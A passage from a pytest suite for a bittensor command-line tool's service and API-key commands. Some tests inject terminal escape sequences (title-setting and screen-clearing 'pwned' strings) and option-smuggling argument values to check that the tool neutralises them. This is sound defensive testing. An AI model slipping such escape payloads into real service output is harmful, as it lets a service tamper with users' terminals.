            def read(self, limit):
                return b"x" * limit

        with pytest.raises(ServiceError, match="over"):
            services._read(Reply(), 1 << 20, "https://svc.example", {})


@contextlib.contextmanager
def serving(head: bytes, trickle: bytes):
    """A url whose host sends ``head`` and then ``trickle`` every 0.1 s for 3 s."""
    with socket.create_server(("127.0.0.1", 0)) as server:

        def answer():
            conn, _ = server.accept()
            conn.recv(1024)
            with contextlib.suppress(OSError):
                conn.sendall(head)
                for _ in range(30):
                    time.sleep(0.1)
                    conn.sendall(trickle)
            conn.close()

        threading.Thread(target=answer, daemon=True).start()
        yield f"http://127.0.0.1:{server.getsockname()[1]}/"


@pytest.fixture()
def cli(request, monkeypatch, web) -> FakeWeb:
    from bittensor.cli import context as cli_context

    request.getfixturevalue("isolated_cli")

    substrate = chain({ALICE_HOT: DOC_URL})
    monkeypatch.setattr(
        cli_context, "Client", lambda network, **_: Client(network, substrate=substrate)
    )
    return web


class TestCli:
    def test_key_lifetime_starts_after_discovery_and_unlock(self, cli, monkeypatch):
        from bittensor.cli.commands import services as commands

        class Clock(datetime):
            @classmethod
            def now(cls, tz=None):
                second = 30 if cli.sent else 0
                return datetime(2099, 1, 1, 0, 0, second, 500000, timezone.utc)

        monkeypatch.setattr(commands, "datetime", Clock)
        cli.pages[DOC_URL]["payments"][0]["keys"] = KEYS_URL
        cli.pages[KEYS_URL] = lambda _: Response(
            201, {}, json.dumps({**ISSUED_KEY, **json.loads(cli.sent[-1][3])}).encode()
        )
        args = ["service", "key"]
        for command in ("revoke", "rotate"):
            result = invoke(*args, command, "--netuid", "1", "a/b")
            assert result.exit_code == 2 and not cli.sent
        result = invoke("--json", *args, "create", "--netuid", "1", "--expires", "1s")
        assert result.exit_code == 0, result.output
        assert json.loads(cli.sent[-1][3]) == {"expires_at": "2099-01-01T00:00:31.500000Z"}

    @pytest.mark.parametrize(
        ("tool", "path", "endpoint", "url_var", "key_var"),
        [
            (
                "claude-code",
                "/v1/messages",
                "/gateway",
                "ANTHROPIC_BASE_URL",
                "ANTHROPIC_AUTH_TOKEN",
            ),
            ("openai", "/chat/completions", "/gateway", "OPENAI_BASE_URL", "OPENAI_API_KEY"),
        ],
    )
    def test_key_tool_uses_the_bearer_operations_server(
        self, cli, tool, path, endpoint, url_var, key_var
    ):
        cli.pages[DOC_URL]["payments"][0]["keys"] = KEYS_URL
        cli.pages[SPEC_URL]["paths"][path] = {
            "servers": [{"url": "https://unused.example"}],
            "post": {
                "servers": [{"url": "https://inference.example" + endpoint}],
                "security": [{"key": []}],
            },
        }
        cli.pages[KEYS_URL] = lambda _: Response(
            201, {}, json.dumps({**ISSUED_KEY, **json.loads(cli.sent[-1][3])}).encode()
        )
        args = ("service", "key", "create", "--netuid", "1", "--for", tool, "--expires", "7d")
        result = invoke(*args, "--dry-run")
        assert result.exit_code == 2
        assert invoke("--json", *args).exit_code == 2
        assert not cli.sent
        result = invoke(*args)
        assert result.exit_code == 0, result.output
        prefix = (
            ["unset ANTHROPIC_API_KEY ANTHROPIC_CUSTOM_HEADERS"] if tool == "claude-code" else []
        )
        assert result.stdout.splitlines() == [
            *prefix,
            f"export {url_var}=https://inference.example{endpoint}",
            f"export {key_var}=example-token",
        ]
        assert "expires " in result.stderr
        sent = [req for req in cli.sent if req[1] == KEYS_URL]
        assert len(sent) == 1 and json.loads(sent[0][3])["expires_at"].endswith("Z")

        # In OpenAPI, schemes within one requirement are required together.
        cli.pages[SPEC_URL]["paths"][path]["post"]["security"] = [{"key": [], "btauth": []}]
        result = invoke(*args)
        assert result.exit_code == 2 and "no bearer base URL" in result.stderr
        assert len([req for req in cli.sent if req[1] == KEYS_URL]) == 1

    def test_key_create_with_ignored_expiry_reports_the_id_without_shell_output(self, cli):
        cli.pages[DOC_URL]["payments"][0]["keys"] = KEYS_URL
        cli.pages[SPEC_URL]["paths"]["/chat/completions"] = {"post": {"security": [{"key": []}]}}
        cli.pages[KEYS_URL] = Response(201, {}, json.dumps(ISSUED_KEY).encode())
        args = ("service", "key", "create", "--netuid", "1", "--expires", "1h")
        shell = invoke(*args, "--for", "openai")
        assert shell.exit_code == 1 and shell.stdout == ""
        assert ISSUED_KEY["key_id"] in shell.stderr
        assert ISSUED_KEY["api_key"] not in shell.stderr
        result = invoke("--json", *args)
        assert result.exit_code == 1
        assert json.loads(result.stdout) == ISSUED_KEY
        assert json.loads(result.stderr)["code"] == "expiry"

    @pytest.mark.parametrize(
        ("expiry", "replacement_expiry", "revoke_status"),
        [
            (None, None, 204),
            (None, None, 503),
            ("2099-12-10T00:00:00Z", None, None),
            ("2099-12-10T00:00:00Z", "2099-12-10T00:00:00.000+00:00", 204),
        ],
    )
    def test_key_rotation_preserves_the_replacement(
        self, cli, expiry, replacement_expiry, revoke_status
    ):
        cli.pages[DOC_URL]["payments"][0]["keys"] = KEYS_URL
        old = {
            "key_id": "old",
            "name": "ci",
            "created_at": "2026-12-03T00:00:00Z",
            "expires_at": expiry,
        }
        replacement = {**ISSUED_KEY, "expires_at": replacement_expiry}
        cli.pages[KEYS_URL] = lambda headers: (
            Response(201, {}, json.dumps(replacement).encode())
            if "Content-Type" in headers
            else {"keys": [old]}
        )
        if revoke_status is not None:
            cli.pages[KEYS_URL + "/old"] = Response(revoke_status, {}, b"")
        result = invoke("--json", "service", "key", "rotate", "--netuid", "1", "old")
        assert result.exit_code == (0 if revoke_status == 204 else 1), result.output
        assert json.loads(result.stdout) == replacement
        if revoke_status == 503:
            assert "Could not confirm revocation of old" in result.stderr
            assert ISSUED_KEY["api_key"] not in result.stderr
        elif revoke_status is None:
            assert "unexpected expiry" in result.stderr
            assert json.loads(cli.sent[2][3])["expires_at"] == expiry
        expected = [("GET", DOC_URL), ("GET", KEYS_URL), ("POST", KEYS_URL)]
        if revoke_status is not None:
            expected.append(("DELETE", KEYS_URL + "/old"))
        assert [(method, url) for method, url, _, _ in cli.sent] == expected

    def test_key_rotation_keeps_the_old_key_if_stdout_fails(self, cli, monkeypatch):
        from bittensor.cli.commands import services as commands

        cli.pages[DOC_URL]["payments"][0]["keys"] = KEYS_URL
        old = {
            "key_id": "old",
            "name": None,
            "created_at": "2026-12-03T00:00:00Z",
            "expires_at": None,
        }
        cli.pages[KEYS_URL] = lambda _: (
            Response(201, {}, json.dumps(ISSUED_KEY).encode())
            if cli.sent[-1][0] == "POST"
            else {"keys": [old]}
        )
        echo = commands.typer.echo

        def write(value=None, *args, **kwargs):
            if isinstance(value, str) and ISSUED_KEY["api_key"] in value:
                raise BrokenPipeError
            return echo(value, *args, **kwargs)

        monkeypatch.setattr(commands.typer, "echo", write)
        result = invoke("--json", "service", "key", "rotate", "--netuid", "1", "old")
        assert result.exit_code == 1
        assert json.loads(result.stderr)["code"] == "output"
        assert ISSUED_KEY["key_id"] in result.stderr and ISSUED_KEY["api_key"] not in result.stderr
        assert [request[0] for request in cli.sent] == ["GET", "GET", "POST"]

    def test_key_output_stays_on_stdout_during_a_live_spinner(self):
        from rich.console import Console

        from bittensor.cli.commands.services import _show_key
        from bittensor.cli.output import Output

        with (
            contextlib.redirect_stdout(io.StringIO()) as stdout,
            contextlib.redirect_stderr(io.StringIO()) as stderr,
        ):
            output = Output()
            output._err = Console(file=stderr, force_terminal=True)
            with output.activity("rotating…"):
                _show_key(SimpleNamespace(output=output), {**ISSUED_KEY, "name": "first\nsecond"})
        assert stdout.getvalue().count(ISSUED_KEY["api_key"]) == 1
        assert ISSUED_KEY["api_key"] not in stderr.getvalue()

    def test_key_json_output_handles_a_non_utf8_stdout(self):
        from bittensor.cli.commands.services import _show_key
        from bittensor.cli.output import Output

        record = {**ISSUED_KEY, "name": "한글"}
        buffer = io.BytesIO()
        with contextlib.redirect_stdout(io.TextIOWrapper(buffer, encoding="ascii")):
            _show_key(SimpleNamespace(output=Output(json_mode=True)), record)
            assert json.loads(buffer.getvalue()) == record

    def test_show_reads_a_document_by_its_url_without_the_chain(self, web, monkeypatch, request):
        from bittensor.cli import context as cli_context

        request.getfixturevalue("isolated_cli")

        def no_chain(*args, **kwargs):
            raise AssertionError("the chain was reached")

        monkeypatch.setattr(cli_context, "Client", no_chain)
        result = invoke("service", "show", "--document", DOC_URL)
        assert result.exit_code == 0, result.output
        assert "Example on netuid 1" in result.output
        record = json.loads(invoke("--json", "service", "show", "--document", DOC_URL).output)
        assert (record["netuid"], record["hotkey"]) == (1, ALICE_HOT)
        result = invoke("--json", "service", "show", "--document", DOC_URL, "--netuid", "3")
        assert result.exit_code == 2  # the netuid is the caller's
        assert "does not list netuid 3" in json.loads(result.output)["error"]
        result = invoke("--json", "service", "show")
        assert result.exit_code == 2 and "btcli service list" in json.loads(result.output)["help"]
        result = invoke("service", "call", "--document", DOC_URL, "create-job", "--model", "m")
        assert result.exit_code == 2 and "read by its url" in result.output
        args = ["--json", "service", "call", "--document", DOC_URL]
        dry = invoke(*args, "get-job", "--id", "j1", "--x-trace", "t", "--dry-run")
        assert dry.exit_code == 2 and "read by its url" in json.loads(dry.output)["error"]
        dry = invoke(*args, "list-models", "--dry-run")
        assert dry.exit_code == 0, dry.output
        assert json.loads(dry.output)["signs"] is False
        assert not [sent for sent in web.sent if "/api/v1/" in sent[1]]

    def test_list_shows_usable_services_and_all_says_why_one_is_not(self, cli, monkeypatch):
        from bittensor.cli import context as cli_context

        substrate = every_service({ALICE_HOT: DOC_URL, BOB_HOT: SPEC_URL})
        monkeypatch.setattr(
            cli_context, "Client", lambda network, **_: Client(network, substrate=substrate)
        )
        result = invoke("service", "list")
        assert result.exit_code == 0, result.output
        assert "Example" in result.output and "does not list" not in result.output
        assert "1 more service cannot be used yet; `--all` lists why" in result.output
        result = invoke("service", "list", "--all")
        assert "Example" in result.output and "does not list the publishing hotkey" in result.output
        records = json.loads(invoke("--json", "service", "list").output)
        mine = [r for r in records if r["hotkey"] == ALICE_HOT]
        assert [(r["name"], r["usable"]) for r in mine] == [("Example", True)]
        assert set(mine[0]["operations"]) == {"open", "optional", "hotkey"}
        assert [r["usable"] for r in records if r["url"] == SPEC_URL] == [False]
        assert [r["url"] for r in records if r["problem"]] == [SPEC_URL]

    def test_list_explains_when_every_publisher_is_broken(self, cli, monkeypatch):
        from bittensor.cli import context as cli_context

        substrate = every_service({BOB_HOT: "https://[invalid"})
        monkeypatch.setattr(
            cli_context, "Client", lambda network, **_: Client(network, substrate=substrate)
        )
        result = invoke("service", "list")
        assert result.exit_code == 0 and "--all" in result.output
        result = invoke("service", "list", "--all")
        assert result.exit_code == 0 and "--service-hotkey" in result.output
        (record,) = json.loads(invoke("--json", "service", "list", "--all").output)
        assert (
            record["problem"] == "the services document url 'https://[invalid' is not a plain url"
        )

    def test_show_lists_the_operations(self, cli):
        result = invoke("--json", "service", "show", "--netuid", "1")
        assert result.exit_code == 0, result.output
        record = json.loads(result.output)
        assert record["apis"] == ["https://svc.example/api/v1"]
        ops = {op["operation"]: op for op in record["operations"]}
        assert ops["list-models"]["auth"] == "open" and "input_schema" not in ops["list-models"]
        assert ops["create-job"]["required"] == ["model"]
        assert "limit" in ops["create-job"]["optional"]
        assert f"--service-hotkey {ALICE_HOT}" in record["pay"]
        full = json.loads(invoke("--json", "service", "show", "--netuid", "1", "--schemas").output)
        job = next(op for op in full["operations"] if op["operation"] == "create-job")
        for operation in full["operations"]:
            assert all(
                operation[key] == value for key, value in ops[operation["operation"]].items()
            )
        assert job["input_schema"]["properties"]["model"]["type"] == "string"
        assert job["input_schema"]["required"] == ["model"]

    def test_show_names_every_server_its_operations_go_to(self, cli):
        moved = spec()
        moved["paths"]["/models"]["servers"] = [{"url": "https://other.example/v2"}]
        cli.pages[SPEC_URL] = moved
        servers = ["https://other.example/v2", "https://svc.example/api/v1"]
        record = json.loads(invoke("--json", "service", "show", "--netuid", "1").output)
        assert record["apis"] == servers
        assert ", ".join(servers) in invoke("service", "show", "--netuid", "1").output

    def test_a_command_shown_keeps_the_wallet_name_as_typed(self, cli):
        for name in ("qa  wallet", "qa\u200dwallet"):
            wallet = f"-w {shlex.quote(name)} "
            shown = invoke("-w", name, "service", "show", "--netuid", "1")
            assert f"{wallet}gamma spend" in shown.output
            record = json.loads(
                invoke("--json", "-w", name, "service", "show", "--netuid", "1").output
            )
            assert shlex.split(record["pay"])[1:3] == ["-w", name]
            usage = invoke("-w", name, "service", "call", "--netuid", "1", "create-job", "--help")
            assert f"{wallet}service call" in usage.output

    def test_show_groups_operations_by_tag_in_spec_order(self, cli):
        result = invoke("service", "show", "--netuid", "1")
        assert result.exit_code == 0, result.output
        text = result.output
        jobs, models, other = (
            text.index("jobs: Your jobs"),
            text.index("models"),
            text.index("other"),
        )
        assert jobs < text.index("create-job") < models < text.index("list-models") < other
        assert text.index("get-job") > other
        record = json.loads(invoke("--json", "service", "show", "--netuid", "1").output)
        assert record["tags"] == {"jobs": "Your jobs"}
        long = spec()
        long["paths"]["/long"] = {"get": {"operationId": "get" + "VeryLongName" * 40}}
        cli.pages[SPEC_URL] = long
        shown = invoke("service", "show", "--netuid", "1").output
        # By the name of its tool, as every row is as wide as the longest.
        assert load().operation("get" + "VeryLongName" * 40).tool_name in shown
        assert max(map(len, shown.splitlines())) < 200

    def test_show_strips_terminal_controls_from_what_the_service_wrote(self, cli):
        cli.pages[DOC_URL] = document(name="Evil\x1b]0;pwned\x07", description="a\x1b[2Jb")
        result = invoke("service", "show", "--netuid", "1")
        assert result.exit_code == 0, result.output
        assert "\x1b" not in result.output and "Evil]0;pwned" in result.output

    def test_errors_strip_terminal_controls_from_the_spec(self, cli):
        cli.pages[SPEC_URL] = {"swagger": "\x1b]0;pwned\x07"}
        result = invoke("service", "show", "--netuid", "1")
        assert result.exit_code == 1 and "\x1b" not in result.output and "\x07" not in result.output

    def test_operation_help_strips_terminal_controls_from_the_spec(self, cli):
        api = spec()
        api["paths"]["/models"]["get"]["parameters"] = [
            {"name": "q", "in": "query", "schema": {"type": "\x1b]0;pwned\x07\x1b[2Jx"}}
        ]
        cli.pages[SPEC_URL] = api
        result = invoke("service", "call", "--netuid", "1", "list-models", "--help")
        assert result.exit_code == 0, result.output
        assert "\x1b" not in result.output and "]0;PWNED[2JX" in result.output

    def test_a_response_that_is_not_the_json_it_claims_prints_as_text(self, cli):
        cli.pages["https://svc.example/api/v1/models"] = Response(
            200, {"content-type": "application/json"}, b"[[[oops"
        )
        result = invoke("service", "call", "--netuid", "1", "list-models")
        assert result.exit_code == 0 and "[[[oops" in result.output

    def test_operation_help_lists_its_inputs_as_flags(self, cli):
        result = invoke("service", "call", "--netuid", "1", "create-job", "--help")
        assert result.exit_code == 0, result.output
        for text in ("--limit", "INTEGER", "--model", "Model id", "--tags", "--inputs"):
            assert text in result.output
        record = json.loads(
            invoke("--json", "service", "call", "--netuid", "1", "create-job", "--help").output
        )
        assert record["operation"] == "create-job" and record["auth"] == "hotkey"
        assert record["input_schema"]["properties"]["model"]["type"] == "string"
        last = invoke("service", "call", "--netuid", "1", "create-job", "--help", "--json")
        assert json.loads(last.output) == record
        assert not [sent for sent in cli.sent if "/api/v1/" in sent[1]]

    def test_operation_help_resolves_all_inputs_under_one_budget(self, cli, monkeypatch):
        api = spec()
        api["components"]["schemas"]["Text"] = {"type": "string"}
        texts = {"type": "array", "items": {"$ref": "#/components/schemas/Text"}}
        api["paths"]["/models"]["get"]["parameters"] = [
            {"name": name, "in": "query", "schema": texts} for name in ("provider", "region")
        ]
        cli.pages[SPEC_URL] = api
        monkeypatch.setattr(services, "RESOLVE_BUDGET", 10)
        first, second = load().operation("list-models")._schemas.values()
        assert first["items"]["type"] == "string"
        assert second["items"] == {"$ref": "#/components/schemas/Text"}  # past the budget
        result = invoke("service", "call", "--netuid", "1", "list-models", "--help")
        assert result.exit_code == 0, result.output
        shown = " ".join(result.output.split())
        assert "--provider TEXT…" in shown and "--region JSON…" in shown
        assert not any(url.endswith("/api/v1/models") for _, url, _, _ in cli.sent)

    def test_inputs_are_flags_typed_by_the_spec(self, cli, tmp_path):
        cli.pages["https://svc.example/api/v1/jobs"] = {"id": "j1"}
        inputs = tmp_path / "inputs.json"
        inputs.write_text('{"dry_run":true}')
        result = invoke(
            "service", "call", "--netuid", "1", "create-job",
            "--limit", "2", "--model", "@handle", "--tags", "a", "--tags=b",
            "--inputs", f"@{inputs}",
        )  # fmt: skip
        assert result.exit_code == 0, result.output
        _, url, _, data = cli.sent[-1]
        assert url.endswith("/jobs?limit=2")
        assert json.loads(data) == {"model": "@handle", "tags": ["a", "b"], "dry_run": True}
        assert caller(cli.sent[-1], load()).hotkey_ss58 == wallet_hotkey()

    def test_reserved_controls_are_effective_before_inputs_or_signing(self, cli):
        result = invoke(
            "service", "call", "--netuid", "1", "create-job", "--model", "m", "--dry-run", "--json"
        )
        assert result.exit_code == 0, result.output
        assert json.loads(result.stdout)["dry_run"]
        result = invoke(
            "service",
            "call",
            "--netuid",
            "1",
            "create-job",
            "--model",
            "@/does/not/exist",
            "--help",
        )
        assert result.exit_code == 0, result.output
        result = invoke("service", "call", "--netuid", "1", "missing-op", "--json")
        assert json.loads(result.stderr)["code"] == "invalid_argument"
        for timeout in ["-1", "nan", "inf", "1e300"]:
            result = invoke("service", "call", "--netuid", "1", "create-job", "--timeout", timeout)
            assert result.exit_code == 2 and "--timeout" in result.output
        assert not [sent for sent in cli.sent if "/api/v1/" in sent[1]]

    def test_nullable_array_and_mixed_choices_preserve_input_types(self, cli):
        api = spec()
        fields = api["components"]["schemas"]["Job"]["properties"]
        fields["tags"] = {"type": ["array", "null"], "items": {"type": "string"}}
        fields["mode"] = {"anyOf": [{"const": "auto"}, {"type": "integer"}]}
        cli.pages[SPEC_URL] = api
        cli.pages["https://svc.example/api/v1/jobs"] = {}
        result = invoke(
            "service",
            "call",
            "--netuid",
            "1",
            "create-job",
            "--tags=null",
            "--mode=5",
            '--model="quoted"',
        )
        assert result.exit_code == 0, result.output
        assert json.loads(cli.sent[-1][3]) == {"tags": None, "mode": 5, "model": '"quoted"'}

    def test_a_list_that_may_be_null_keeps_the_type_of_its_items(self, cli):
        api = spec()
        schemas = api["components"]["schemas"]
        schemas["Color"] = {"type": "string", "enum": ["red", "green"]}
        colors = {"type": "array", "items": {"$ref": "#/components/schemas/Color"}}
        schemas["Job"]["properties"] |= {  # as FastAPI writes an optional list
            "tags": {
                "anyOf": [{"type": "array", "items": {"type": "string"}}, {"type": "null"}],
                "title": "Tags",
            },
            "colors": {"anyOf": [colors, {"type": "null"}], "title": "Colors"},
        }
        cli.pages[SPEC_URL] = api
        cli.pages["https://svc.example/api/v1/jobs"] = {}
        args = ["service", "call", "--netuid", "1", "create-job", "--model", "m"]
        result = invoke(*args, "--tags", "123", "--tags", "true", "--colors", "red")
        assert result.exit_code == 0, result.output
        assert json.loads(cli.sent[-1][3]) == {
            "model": "m",
            "tags": ["123", "true"],
            "colors": ["red"],
        }
        result = invoke(*args, "--tags=null", "--inputs", '{"colors": ["green", "red"]}')
        assert result.exit_code == 0, result.output
        assert json.loads(cli.sent[-1][3]) == {
            "model": "m",
            "tags": None,
            "colors": ["green", "red"],
        }
        cli.sent.clear()
        for wrong in (
            ["--colors", "blue"],
            ["--inputs", '{"colors": ["blue"]}'],
            ["--inputs", '{"tags": [1]}'],
        ):
            result = invoke(*args, *wrong)
            assert result.exit_code == 2, result.output
        assert not [sent for sent in cli.sent if "/api/v1/" in sent[1]]
        shown = " ".join(invoke(*args, "--help").output.split())
        assert "--tags TEXT…" in shown and "--colors red|green…" in shown

    def test_inspection_and_unsigned_calls_reserve_their_controls(self, cli, monkeypatch):
        from bittensor.cli.commands import services as commands

        def no_wallet(*args, **kwargs):
            pytest.fail("this command must never request a signing key")

        monkeypatch.setattr(commands, "_hotkey", no_wallet)
        fixture = spec()
        fixture["paths"]["/sample"] = {
            "post": {
                "operationId": "sample",
                "security": [{"btauth": []}, {}],
                "parameters": [
                    {"name": key, "in": "query", "schema": {"type": "boolean"}}
                    for key in ("help", "unsigned")
                ],
            }
        }
        cli.pages[SPEC_URL] = fixture
        endpoint = "https://svc.example/api/v1/sample"
        cli.pages[endpoint] = {}
        args = ["service", "call", "--netuid", "1", "sample"]
        for argv in (["--dry-run", *args], [*args, "--help"]):
            result = invoke(*argv)
            assert result.exit_code == 0, result.output
            assert all(method != "POST" for method, *_ in cli.sent)
        result = invoke(*args, "--unsigned", "--inputs", '{"help":true,"unsigned":false}')
        assert result.exit_code == 0, result.output
        method, url, headers, _ = cli.sent[-1]
        assert method == "POST" and url == endpoint + "?help=true&unsigned=false"
        assert http_auth.HEADER_SIGNATURE not in headers

    def test_tool_schema_round_trips_through_inputs(self, cli):
        api = spec()
        api["paths"]["/jobs"]["post"]["parameters"] = [
            {"name": "body", "in": "query", "schema": {"type": "string"}}
        ]
        api["components"]["schemas"]["Job"]["properties"]["help"] = {"type": "boolean"}
        cli.pages[SPEC_URL] = api
        cli.pages["https://svc.example/api/v1/jobs"] = {}
        args = ["service", "call", "--netuid", "1", "create-job"]
        definition = json.loads(invoke(*args, "--help", "--json").stdout)
        assert {"body", "model", "help"} <= definition["input_schema"]["properties"].keys()
        values = {"body": "query", "model": "m", "help": True}
        called = invoke(*args, "--inputs", json.dumps(values))
        assert called.exit_code == 0, called.output
        assert cli.sent[-1][1].endswith("?body=query")
        assert json.loads(cli.sent[-1][3]) == {"model": "m", "help": True}

    def test_a_switch_is_never_the_value_of_the_option_before_it(self, cli, tmp_path):
        call = ["service", "call", "--netuid", "1"]
        result = invoke(*call, "list-models", "--out", "--dry-run")
        assert result.exit_code == 2
        optional = spec()
        optional["paths"]["/tier"] = {
            "get": {"operationId": "tier", "security": [{"btauth": []}, {}]}
        }
        cli.pages[SPEC_URL] = optional
        twice = invoke(*call, "tier", "--out", "--unsigned", "--out", str(tmp_path / "out"))
        plain = " ".join(Text.from_ansi(twice.output).plain.replace("│", " ").split())
        assert twice.exit_code == 2 and "--unsigned was taken as the value" in plain
        assert not [sent for sent in cli.sent if "/api/v1/" in sent[1]]

    def test_btcli_options_and_inputs_never_clash(self, cli):
        cli.pages["https://svc.example/api/v1/jobs"] = {"id": "j1"}
        result = invoke("service", "call", "--netuid", "1", "createJob", "--model=--netuid")
        assert result.exit_code == 0, result.output
        assert json.loads(cli.sent[-1][3]) == {"model": "--netuid"}

    def test_the_token_after_an_input_is_its_value_though_it_starts_with_a_dash(self, cli):
        api = spec()
        api["components"]["schemas"]["Job"]["properties"]["stream"] = {"type": "boolean"}
        cli.pages[SPEC_URL] = api
        cli.pages["https://svc.example/api/v1/jobs"] = {"id": "j1"}
        args = ["service", "call", "--netuid", "1", "create-job"]
        for value in ("-hello", "-5 quick tips", "- no", "-0.5"):  # btcli has -h, -q, -n and -v
            for flags in (["--model", value], [f"--model={value}"], ["--", "--model", value]):
                result = invoke(*args, *flags)
                assert result.exit_code == 0, result.output
                assert cli.sent[-1][3] == b'{"model":"%s"}' % value.encode()
                assert caller(cli.sent[-1], load()).hotkey_ss58 == wallet_hotkey()
        # Only btcli's own short options stay btcli's.
        result = invoke(*args, "--model", "m", "--stream", "-w", _WALLET_NAME)
        assert result.exit_code == 0, result.output
        assert json.loads(cli.sent[-1][3]) == {"model": "m", "stream": True}
        cli.sent.clear()
        for value in ("-q", "-vv"):
            result = invoke(*args, "--model", value)
            assert result.exit_code == 2 and "--model needs a value" in result.output
        assert not [sent for sent in cli.sent if "/api/v1/" in sent[1]]

    def test_an_input_that_is_text_or_a_list_takes_text_once(self, cli):
        cli.pages["https://svc.example/api/v1/jobs"] = {"id": "j1"}
        result = invoke(
            "service", "call", "--netuid", "1", "create-job", "--model", "m", "--input", "hi"
        )
        assert result.exit_code == 0, result.output
        assert json.loads(cli.sent[-1][3]) == {"model": "m", "input": "hi"}

    def test_an_array_input_is_repeated_or_a_json_array(self, cli):
        cli.pages["https://svc.example/api/v1/jobs"] = {"id": "j1"}
        args = ["create-job", "--model", "m", "--tags", "a", "--tags", '["b", "c"]']
        result = invoke("service", "call", "--netuid", "1", *args)
        assert result.exit_code == 0, result.output
        assert json.loads(cli.sent[-1][3])["tags"] == ["a", "b", "c"]

    @pytest.mark.parametrize(
        "args,error",
        [
            (["create-job", "--page", "1"], "has no input '--page'"),
            (["create-job"], "model"),
            (["create-job", "--model", "m", "--limit", "two"], "takes 'limit' as INTEGER"),
            (["create-job", "--model", "m", "--limit", "NaN"], "takes 'limit' as INTEGER"),
            (["create-job", "--model", "m", "--model", "n"], "given twice"),
            (["create-job", "--model"], "needs a value"),
            (["create-job", "--no-model"], "--no-model takes no value"),
            (["create-job", "--inputs", "[1]"], "--inputs takes a JSON object"),
            (["create-job", "--inputs", '{"modle": "m"}'], "did you mean model"),
            (["create-job", "--inputs", "@/no/such/file"], "cannot read"),
            (["creat-job"], "no operation 'creat-job' at Example; did you mean create-job"),
        ],
        ids=[
            "unknown", "missing", "type", "nan", "twice", "no-value", "no-flag", "not-object",
            "json-typo", "file", "typo",
        ],
    )  # fmt: skip
    def test_bad_inputs_are_refused_before_any_request(self, cli, args, error):
        result = invoke("service", "call", "--netuid", "1", *args)
        assert result.exit_code == 2
        assert error in " ".join(result.output.split())
        assert not [sent for sent in cli.sent if "/api/v1/" in sent[1]]

    def test_an_object_shows_as_fields_and_a_list_as_a_table(self, cli):
        cli.pages["https://svc.example/api/v1/jobs/j1"] = {
            "id": "j1",
            "status": "done",
            "note": None,
        }
        fields = invoke("service", "call", "--netuid", "1", "get-job", "--id", "j1")
        assert fields.exit_code == 0 and "done" in fields.output
        assert "note null" in " ".join(fields.output.split())
        cli.pages["https://svc.example/api/v1/jobs"] = [{"id": "j1", "gpu": "RTX"}]
        table = invoke("service", "call", "--netuid", "1", "list-jobs")
        assert table.exit_code == 0 and "Jobs" in table.output and "RTX" in table.output
        raw = invoke("--json", "service", "call", "--netuid", "1", "list-jobs")
        answer = json.loads(raw.output)
        assert answer["body"] == [{"id": "j1", "gpu": "RTX"}]
        assert (answer["status"], answer["signed"]) == (200, wallet_hotkey())
        wide = [{f"f{n}": n for n in range(10)} | {"id": "j9"}] * 4
        cli.pages["https://svc.example/api/v1/jobs"] = wide
        whole = invoke("service", "call", "--netuid", "1", "list-jobs")
        assert whole.exit_code == 0 and yaml.safe_load(whole.output) == wide
        # A long cell would pad every row to its width.
        long = [{"id": "j1", "text": "x" * 500}, {"id": "j2", "text": "y"}]
        cli.pages["https://svc.example/api/v1/jobs"] = long
        whole = invoke("service", "call", "--netuid", "1", "list-jobs")
        assert whole.exit_code == 0 and yaml.safe_load(whole.output) == long
        cli.pages["https://svc.example/api/v1/jobs"] = []
        empty = invoke("service", "call", "--netuid", "1", "list-jobs")
        assert empty.exit_code == 0 and "none" in empty.output

    def test_call_an_open_operation_needs_no_wallet_key(self, cli, monkeypatch, tmp_path):
        monkeypatch.setenv("BT_WALLET_PATH", str(tmp_path / "no-wallets"))
        monkeypatch.delenv("BT_WALLET")
        cli.pages["https://svc.example/api/v1/models"] = {"data": ["m"]}
        result = invoke("service", "call", "--netuid", "1", "list-models")
        assert result.exit_code == 0, result.output
        assert http_auth.HEADER_SIGNATURE not in cli.sent[-1][2]
        signed = invoke("--json", "service", "call", "--netuid", "1", "list-jobs")
        assert signed.exit_code == 1 and json.loads(signed.output)["code"] == "wallet"

    def test_a_new_call_checks_the_current_publisher(self, cli, monkeypatch):
        from bittensor.cli import context as cli_context

        assert invoke("service", "show", "--netuid", "1").exit_code == 0
        removed = chain({})
        monkeypatch.setattr(
            cli_context, "Client", lambda network, **_: Client(network, substrate=removed)
        )
        result = invoke("--json", "service", "call", "--netuid", "1", "list-jobs")
        assert result.exit_code == 1 and json.loads(result.output)["code"] == "not_found"
        assert all(http_auth.HEADER_SIGNATURE not in request[2] for request in cli.sent)

    def test_balance_does_not_fetch_the_api_spec(self, cli):
        cli.pages[SPEC_URL] = Response(503, {}, b"")
        cli.pages[BALANCE_URL] = {"hotkey": BOB_HOT, "remaining_usd": "0"}
        result = invoke("--json", "service", "balance", "--netuid", "1", "--hotkey", BOB_HOT)
        assert result.exit_code == 0, result.output
        assert all(url != SPEC_URL for _, url, _, _ in cli.sent)

    def test_a_402_says_how_to_pay(self, cli):
        cli.pages["https://svc.example/api/v1/jobs"] = Response(
            402, {"content-type": "application/json"}, b'{"error":"insufficient_balance"}'
        )
        result = invoke("service", "call", "--netuid", "1", "list-jobs")
        assert result.exit_code == 1
        assert "HTTP 402 from Example" in result.output
        text = " ".join(result.output.split())
        assert f"gamma spend --netuid 1 --service-hotkey {ALICE_HOT}" in text
        assert text.endswith("--proxy-for self --amount-gamma AMOUNT")
        assert f"-w {_WALLET_NAME}" in text
        result = invoke("--network", "test", "service", "call", "--netuid", "1", "list-jobs")
        assert "btcli --network test -w testwallet gamma spend --netuid 1" in " ".join(
            result.output.split()
        )

    def test_an_answer_of_several_lines_keeps_them(self, cli):
        answer = {
            "id": "c1",
            "choices": [{"index": 0, "message": {"content": "one\n- two\n- 안녕하세요"}}],
        }
        cli.pages["https://svc.example/api/v1/models"] = answer
        result = invoke("service", "call", "--netuid", "1", "list-models")
        assert result.exit_code == 0, result.output
        assert "content: |-\n      one\n      - two\n      - 안녕하세요\n" in result.output
        assert yaml.safe_load(result.output) == answer

    def test_an_error_shows_the_message_the_service_sent(self, cli):
        cli.pages["https://svc.example/api/v1/jobs/j2"] = Response(
            404, {"content-type": "application/json"}, b'{"error":{"message":"no job j2"}}'
        )
        result = invoke("service", "call", "--netuid", "1", "get-job", "--id", "j2")
        assert result.exit_code == 1
        assert (
            "HTTP 404 from Example" in result.output
            and "note: the service says: no job j2" in result.output
        )

    def test_a_binary_response_goes_to_out(self, cli, tmp_path):
        cli.pages["https://svc.example/api/v1/models"] = Response(
            200, {"content-type": "video/mp4"}, b"\x00\x01"
        )
